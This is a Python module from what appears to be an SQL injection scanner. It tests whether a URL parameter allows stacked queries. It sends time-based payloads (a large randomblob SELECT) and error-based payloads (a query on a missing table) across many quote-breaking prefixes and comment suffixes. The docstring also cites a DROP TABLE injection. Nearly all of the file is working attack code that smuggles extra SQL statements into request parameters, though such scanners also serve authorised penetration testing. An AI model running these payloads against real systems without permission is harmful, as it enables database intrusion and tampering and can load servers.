"""
Stacked Query Engine — detects if multiple SQL statements can be
executed in one injection (e.g., `'; DROP TABLE...`).

Detection methods:
    1. Time-based: `prefix; SELECT randomblob(100000000);-- suffix`
       → if response delayed 3+ seconds → stacked works
    2. Error-based: `prefix; SELECT * FROM no_such_table_xyz;-- suffix`
       → if "no_such_table_xyz" appears in error → stacked works

Known limitation:
    Node.js sqlite3 (`db.all`) and Python psycopg2 (`cursor.execute`)
    only execute the FIRST statement. Stacked queries will NOT work
    on such drivers even though SQL syntax permits them.
"""

import re
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

SQL_ERROR_PATTERNS = [
    r"sql syntax", r"sqlite_error", r"mysql_fetch", r"mysqli_",
    r"pg_query", r"ora-\d{5}", r"microsoft ole db",
    r"unclosed quotation mark", r"syntax error at or near",
    r"sqlstate\[", r"invalid query", r"no such table",
]
SQL_ERROR_RE = re.compile("|".join(SQL_ERROR_PATTERNS), re.IGNORECASE)

PREFIXES = ["'", "')", "'))", "')))", '"', '")', '"))', "')) "]
SUFFIXES = ["-- ", "--", "#", "/*"]


def _get_param_url(url: str, param: str, value: str) -> str:
    parsed = urlparse(url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [value]
    return urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))


def _send(url: str, timeout: int = 15):
    from .request_helper import send_request
    response, elapsed, _error = send_request("GET", url, timeout=timeout)
    return response, elapsed


def detect_stacked(url: str, param: str, base_value: str = "test") -> dict:
    """Detect if stacked queries work on a parameter."""
    t_start = time.monotonic()

    # Baseline timing
    base_url = _get_param_url(url, param, base_value)
    base_resp, base_elapsed = _send(base_url)
    if base_resp is None:
        return {"confirmed": False, "method": "none",
                "prefix": None, "suffix": None,
                "evidence": "baseline request failed",
                "elapsed": round(time.monotonic() - t_start, 2)}

    for prefix in PREFIXES:
        for suffix in SUFFIXES:
            # --- Time-based stacked ---
            payload_t = f"{base_value}{prefix}; SELECT randomblob(100000000);{suffix}"
            resp_t, elapsed_t = _send(
                _get_param_url(url, param, payload_t), timeout=15
            )
            if elapsed_t > base_elapsed + 2.5:
                return {
                    "confirmed": True,
                    "method": "time-based",
                    "prefix": prefix,
                    "suffix": suffix,
                    "evidence": (f"stacked delay: {elapsed_t:.1f}s "
                                 f"vs baseline {base_elapsed:.1f}s"),
                    "elapsed": round(time.monotonic() - t_start, 2),
                }

            # --- Error-based stacked ---
            payload_e = f"{base_value}{prefix}; SELECT * FROM no_such_table_xyz;{suffix}"
            resp_e, _ = _send(_get_param_url(url, param, payload_e))
            if resp_e is not None:
                body = resp_e.text or ""
                if "no_such_table_xyz" in body:
                    return {
                        "confirmed": True,
                        "method": "error-based",
                        "prefix": prefix,
                        "suffix": suffix,
                        "evidence": (f"'no_such_table_xyz' error in response "
                                     f"(status {resp_e.status_code})"),
                        "elapsed": round(time.monotonic() - t_start, 2),
                    }

    return {
        "confirmed": False,
        "method": "none",
        "prefix": None,
        "suffix": None,
        "evidence": "no stacked-query behaviour detected",
        "elapsed": round(time.monotonic() - t_start, 2),
    }


if __name__ == "__main__":
    import sys
    if len(sys.argv) < 3:
        print('usage: python -m core.stacked_engine "<url>" <param>')
        print('example: python -m core.stacked_engine '
              '"http://localhost:3000/rest/products/search?q=test" q')
        sys.exit(1)

    target = sys.argv[1]
    p = sys.argv[2]

    print(f"Stacked query test on: {target}")
    print(f"Parameter: {p}\n")

    r = detect_stacked(target, p)

    if r["confirmed"]:
        print(f"✅ CONFIRMED  (method={r['method']})")
        print(f"   prefix:  {r['prefix']!r}")
        print(f"   suffix:  {r['suffix']!r}")
        print(f"   evidence: {r['evidence']}")
    else:
        print(f"❌ NOT CONFIRMED")
        print(f"   evidence: {r['evidence']}")
    print(f"   elapsed: {r['elapsed']}s")